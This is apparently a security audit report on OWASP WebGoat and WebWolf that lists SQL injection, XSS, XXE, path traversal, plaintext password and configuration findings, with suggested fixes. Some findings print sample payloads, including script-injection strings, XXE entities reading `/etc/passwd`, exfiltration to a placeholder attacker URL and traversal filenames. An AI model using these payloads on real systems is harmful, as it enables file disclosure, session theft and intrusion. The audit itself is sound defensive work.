- **Explanation**: Raw exception messages and database column values are embedded into HTML returned to the browser without escaping. By injecting payloads such as `<script>alert(document.cookie)</script>` into `name`/`auth_tan` (which is reflected in SQL error text or in the returned table cells), an attacker can achieve script execution in the victim's session context, enabling session hijacking or CSRF-token theft.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
...
        statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `Statement.execute()` (no parameter binding). An attacker can break out of the quoted literal (e.g. `name = x' OR '1'='1` or a UNION/`;` stacked statement) to read or modify arbitrary data in the `employees` table, including other users' `auth_tan` values and salaries. The lesson even commits the transaction (`connection.commit()`), so injected UPDATE/DELETE statements take effect, allowing persistent data tampering. Use `PreparedStatement` with bound parameters instead.

### [LOW] Reflected error message output without HTML escaping
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: The raw SQL exception message (which embeds attacker-controlled input from the injected query) is concatenated into HTML returned to the client without escaping. A crafted payload containing `<script>` characters can be reflected into the page and executed in the victim's browser, enabling reflected XSS in the context of the WebGoat application. The message should be HTML-escaped or returned as plain text.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization of untrusted XML via XStream (CVE-2013-7285-style gadget invocation)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:26-42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The endpoint accepts attacker-controlled XML from the `payload` request parameter and deserializes it with XStream without any type allowlist (`xstream.allowTypesByWildcard`/`addPermission` are never configured). XStream's default permissive type handling permits instantiation of arbitrary classes reachable on the classpath, so a crafted payload such as `<contact><firstName>...</firstName></contact>` combined with a dynamic-proxy/gadget chain (e.g. `java.lang.ProcessBuilder`/`javax.script`/`java.beans.EventHandler` style payloads, as in CVE-2013-7285) can trigger side effects during deserialization or on the subsequent `contact.getFirstName()` call — leading to remote code execution on the server. The naive string sanitization (`replace("+","")`, `"> "`, `" <"`) is trivially bypassable (e.g. using `&#x20;` entities, tabs, or nested elements) and provides no real protection. The lesson also leaks internal exception messages back to the client via `output(ex.getMessage())`, aiding exploitation.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [MEDIUM] Reflected XSS via unescaped `field1` parameter in HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return success(this)
    .feedback("xss-reflected-5a-success-console")
    .output(cart.toString())
    .build();
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML fragment that is returned as the response body (`output(cart.toString())`) with no output encoding or sanitization. Any attacker-controlled markup (e.g. `<script>alert(1)</script>`, `<img src=x onerror=...>`) is reflected verbatim into the page and executed in the victim's browser context, enabling session/cookie theft or arbitrary actions as the user. The only guard is a regex (`XSS_PATTERN`) that matches a narrow `<script>alert(...)</script>`/`console.log` shape; it is trivially bypassed with payloads such as `<img src=x onerror=alert(1)>` or `<svg/onload=alert(1)>`, and it is applied only to decide pass/fail, never to encode the output. Note this endpoint is the intentional target of the WebGoat XSS lesson, so the flaw is by design for training purposes, but as written the code contains no escaping and the check is not a security control.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
      Comment comment = comments.parseXml(commentStr, false);
      if (fileContentsForUser.contains(comment.getText())) {
        comment.setText("Nice try, you need to send the file to WebWolf");
      }
      comments.addComment(comment, user, false);
```
- **Explanation**: The raw, attacker-supplied request body (`commentStr`, bound with `consumes = ALL_VALUE`) is handed to an XML parser that resolves DTDs/external entities (this is the "blind" XXE lesson, where the parser is configured to permit external entity resolution so that the entity can be exfiltrated out-of-band to WebWolf). An attacker submits a payload such as:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///home/webgoat/.webgoat/XXE/<user>/secret.txt"> ]>
<comment><text>&xxe;</text></comment>
```

The parser dereferences the `file://` entity, reading the per-user secret file (and any other file readable by the process) and embedding its content into the parsed comment. Because the response is sanitized ("Nice try…"), the attacker cannot see the value directly in the HTTP response — but the entity can be pointed at an attacker-controlled URL (e.g. `http://attacker/?d=`), so the file contents are sent to the attacker out-of-band, which is exactly the blind exfiltration this endpoint enables. Impact: arbitrary local file read (secrets, credentials, configuration) and SSRF to internal hosts via external entity resolution.

### [MEDIUM] Path traversal via unsanitized username used to build file path
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
    File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
    if (!targetDirectory.exists()) {
      targetDirectory.mkdirs();
    }
    try {
      Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: `user.getUsername()` is concatenated directly into a filesystem path with no normalization or containment check. A user registering/logging in with a name containing path separators and `..` (e.g. `../../../../tmp/evil`) causes `secret.txt` to be written outside the intended `webgoat.user.directory/XXE/` sandbox — arbitrary file write (overwriting files writable by the WebGoat process) and directory creation anywhere the process can write. The same traversal also lets the attacker place the secret file at a chosen location, which can then be targeted by the XXE payload above.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection via unhardened StAX parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The `XMLInputFactory` is created with default settings, which enable DTD processing and external entity resolution (`XMLInputFactory.SUPPORT_DTD` and `IS_SUPPORTING_EXTERNAL_ENTITIES` are `true` by default). The only hardening applied is `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA`, and even that is gated behind the `securityEnabled` flag which the code itself marks as "TODO fix me disabled for now" — i.e. the vulnerable path is the one actually taken. `ACCESS_EXTERNAL_DTD` only restricts *external* DTD/schema access; it does not disable DTD processing nor internal entity expansion, so a payload such as:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><author>&xxe;</author><text>hi</text></comment>
```

is parsed with the entity resolved, and the file content is written back into the comment (and reflected to the user / stored in the shared cache), allowing local file disclosure and SSRF to internal endpoints. The parser must be hardened with `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)` and `xif.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false)` (or use a `XMLResolver` that throws), and the `securityEnabled` flag must not be able to disable the protection.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via untrusted XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
          comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts a fully attacker-controlled request body and, whenever the `Content-Type` header contains `application/xml`, hands it straight to an XML parser (`comments.parseXml(commentStr, false)`) with no hardening performed in this class — no `FEATURE_SECURE_PROCESSING`, no disabling of `http://apache.org/xml/features/disallow-doctype-decl`, no `XMLConstants.ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` restriction, and no `setExpandEntityReferences(false)`. The `false` argument explicitly selects the non-hardened parsing mode. An attacker can therefore POST a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

with `Content-Type: application/xml`, causing the parser to resolve the external entity and read local files (or reach out to internal network hosts via `http://`/`gopher://` URIs for SSRF). The resolved content is then stored and echoed back through `comments.addComment(...)` and the assignment feedback, so file contents are disclosed to the client. The `checkSolution()` logic (which merely looks for strings like `usr`, `etc`, `var` in the comment text) confirms the intended exploitation path is reading local files. The XML parsing must be hardened (disable DTDs and external entities) before untrusted input is parsed.

### [LOW] Stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: The full stack trace of any exception (including internal class names, library versions, file paths and, in the XXE case, the contents of resolved entities) is returned in the HTTP response body. This gives an attacker detailed internal implementation information useful for further attacks and may directly leak the exfiltrated file content when the parse fails after entity resolution.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted comment body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
      var comment = comments.parseXml(commentStr, false);
      comments.addComment(comment, user, false);
```
and the endpoint that feeds it:
```java
  @PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
```
- **Explanation**: The endpoint accepts an arbitrary attacker-supplied XML document (`@RequestBody String commentStr`, `consumes = ALL_VALUE`) and hands it to the XML parser with the "safe" flag set to `false`, i.e. with DTD/external-entity processing enabled. An attacker can POST a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the external entity, and the resolved content is stored in the comment text and echoed back to the client (and is even used by `checkSolution()` to detect directory names), allowing local file disclosure and SSRF to arbitrary `http://`/`file://` endpoints (e.g. internal services, cloud metadata endpoints). The lesson even ships a sample DTD (`/xxe/sampledtd`) that demonstrates out-of-band exfiltration via `SYSTEM 'http://.../landing?text=%file;'`. No `disallow-doctype-decl`, no `FEATURE_SECURE_PROCESSING`, and no external-entity/DTD disabling is applied on the request path.

### [LOW] Detailed stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
...
    return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing the user-supplied XML (including parser errors triggered by malformed input) is converted to a full stack trace and returned in the HTTP response body. This discloses internal class names, package structure, library versions and absolute server file paths, which aids further exploitation (e.g. fingerprinting the XML library to tailor XXE payloads) and violates secure error-handling practice.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The uploaded file's client-supplied `originalFilename` is used directly to build the destination path with no sanitization (no stripping of `../`, no rejection of absolute paths, no `getFileName()` normalization). With Spring Boot's default `StandardServletMultipartResolver`, the raw `filename` value from the multipart `Content-Disposition` header is returned, so an attacker can submit a filename such as `../../../../etc/cron.d/evil` or `/etc/passwd`. `Path.resolve()` with an absolute path returns the absolute path itself, and with `..` segments it escapes `destinationDir`. The code then deletes any existing file at that path (`Files.deleteIfExists`) and writes attacker-controlled content there, giving arbitrary file write (and arbitrary file delete) outside the intended per-user upload directory — leading to remote code execution (e.g. overwriting scripts, cron files, or application configuration) or denial of service. The fix is to use only the base name of the filename (e.g. `Paths.get(multipartFile.getOriginalFilename()).getFileName()`), verify the resolved path still starts with `destinationDir.toPath()`, and reject names containing path separators.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are stored and compared in cleartext. Any database dump, backup, log, or SQL-injection read exposes every user's password immediately, and identical passwords are trivially detectable. Passwords must be stored with a salted adaptive hash (bcrypt/PBKDF2/Argon2/scrypt).

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF tokens for the whole application means any state-changing endpoint (including authenticated ones such as `/files`, `/requests`, user settings, and any admin/email-sending actions) can be triggered by a malicious page the victim visits while logged in. The attacker can forge cross-site requests with the victim's session cookie, leading to unauthorized actions (file upload/download manipulation, account changes, etc.). CSRF should be enabled with a `CookieCsrfTokenRepository` and only relaxed for genuinely token-protected endpoints.

### [MEDIUM] Unauthenticated access to file upload/download and request endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-284
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `permitAll()` grants anonymous access to the file upload/download paths and to `POST /files` and `POST /requests`. Combined with the disabled CSRF protection, an unauthenticated attacker can upload arbitrary content and retrieve files without any credentials, and can also abuse these endpoints for mass file storage or to exfiltrate content. Access should require authentication (and authorization) rather than being publicly permitted.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] User passwords persisted in cleartext (no hashing before storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:30-32`
- **CWE**: CWE-256 (Plaintext Storage of a Password) / CWE-312
- **Evidence**:
```java
    public void addUser(final String username, final String password) {
      userRepository.save(new WebWolfUser(username, password));
    }
```
and
```java
    public WebWolfUser loadUserByUsername(final String username) throws UsernameNotFoundException {
      WebWolfUser webGoatUser = userRepository.findByUsername(username);
      ...
      webGoatUser.createUser();
      return webGoatUser;
    }
```
- **Explanation**: The raw password supplied by the caller is handed to the entity and persisted as-is; the only password processing step (`createUser()`) happens *after* the record has already been read back from the repository, i.e. at authentication time rather than before persistence. This means the database (and any backups, dumps, or a read-only replica of it) contains recoverable cleartext credentials for every WebWolf account. Anyone with read access to the datastore — via SQL injection elsewhere in the application, a leaked backup, an over-broad DB role, or a misconfigured admin console — can immediately impersonate any user, including administrative accounts, without needing to crack hashes. Passwords should be encoded with a one-way, salted hash (e.g. bcrypt/argon2 via `PasswordEncoder`) *before* being written to the repository, and the stored value should never be recoverable.

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator `env` and `configprops` endpoints exposed, leaking secrets and configuration
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health, configprops
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints publishes the full Spring `Environment` and configuration properties to any client that can reach them. This includes resolved property values such as `server.ssl.key-store-password`, `spring.security.oauth2.client.registration.github.client-secret`, datasource URLs and any other secret injected via environment variables or properties files. An attacker (or an unauthenticated user if the actuator path is not covered by the application's authentication filter) can request `/WebGoat/actuator/env` or `/WebGoat/actuator/configprops` and harvest credentials and internal configuration, aiding further compromise. Exposure should be restricted to `health` (and `info`) only, with `show-details` limited to authorized users.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, any unhandled exception returns the full server-side stack trace (class names, package structure, file paths, and often fragments of the offending request data) to the client. This is information disclosure that helps an attacker map the application's internals and identify vulnerable library versions. It should be `never` (or `on-param` behind an authenticated profile) in deployed environments.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default value for the TLS keystore password is the trivial string `password`, and the keystore itself is a bundled classpath resource (`goatkeystore.pkcs12`). If the operator enables SSL without overriding `WEBGOAT_KEYSTORE_PASSWORD`, the private key is protected by a publicly known password, and the key material is shipped inside the application artifact. The default should be removed so the application fails fast unless a strong password is supplied.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The account password for user `Jerry` is hardcoded in a file served to every browser. Anyone who can fetch the static lesson asset (unauthenticated) recovers the credential and can authenticate to the `JWT/refresh/login` endpoint directly, bypassing whatever the UI intends. Client-side code can never be a secret store; the credential must be moved to the server side (or the lesson must use a per-user, non-reusable credential).

### [LOW] Authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: `localStorage` is readable by any JavaScript running in the page origin and is not protected by `HttpOnly`. Any XSS flaw elsewhere in the application (or a malicious browser extension/dependency) can exfiltrate both the access and refresh tokens, allowing full account takeover and long-lived impersonation. Tokens should be held in `HttpOnly`, `Secure`, `SameSite` cookies, or kept in memory only.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via `.html()` injection of server-supplied feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The AJAX response body (`data.feedback` / `data.output`) is inserted into the DOM with jQuery `.html()`, which parses and executes attacker-controlled HTML/script. The response content is fully controlled by the lesson endpoint the user submits to, and in several lessons the endpoint reflects the user's submitted parameter back in the feedback/output (e.g. the XSS/HTML-injection assignments). A user submitting `<img src=x onerror=alert(document.cookie)>` gets that markup executed in the victim's own session context, allowing session/token theft and arbitrary actions performed as the authenticated user. `removeSlashesFromJSON()` even strips backslashes (`str.replace(/\\(.)/g, "$1")`), which defeats typical escaping/quoting of payloads before they reach `.html()`. The same unsafe pattern exists in `render()` (line 47) where `this.model.get('content')` is injected with `.html()`. Output should be inserted as text (`.text()`) or sanitized with a strict allow-list sanitizer before rendering.

### [MEDIUM] Untrusted lesson content injected into DOM with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```js
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson `content` model attribute is written into the page as raw HTML. If any part of that content is derived from stored/user-supplied data (e.g. lesson content assembled server-side from user input, or a compromised/attacker-influenced lesson record), arbitrary script executes in the application origin. Combined with the feedback/output injection above, this provides a second DOM XSS sink; content should be sanitized or inserted via `.text()`/a trusted template.
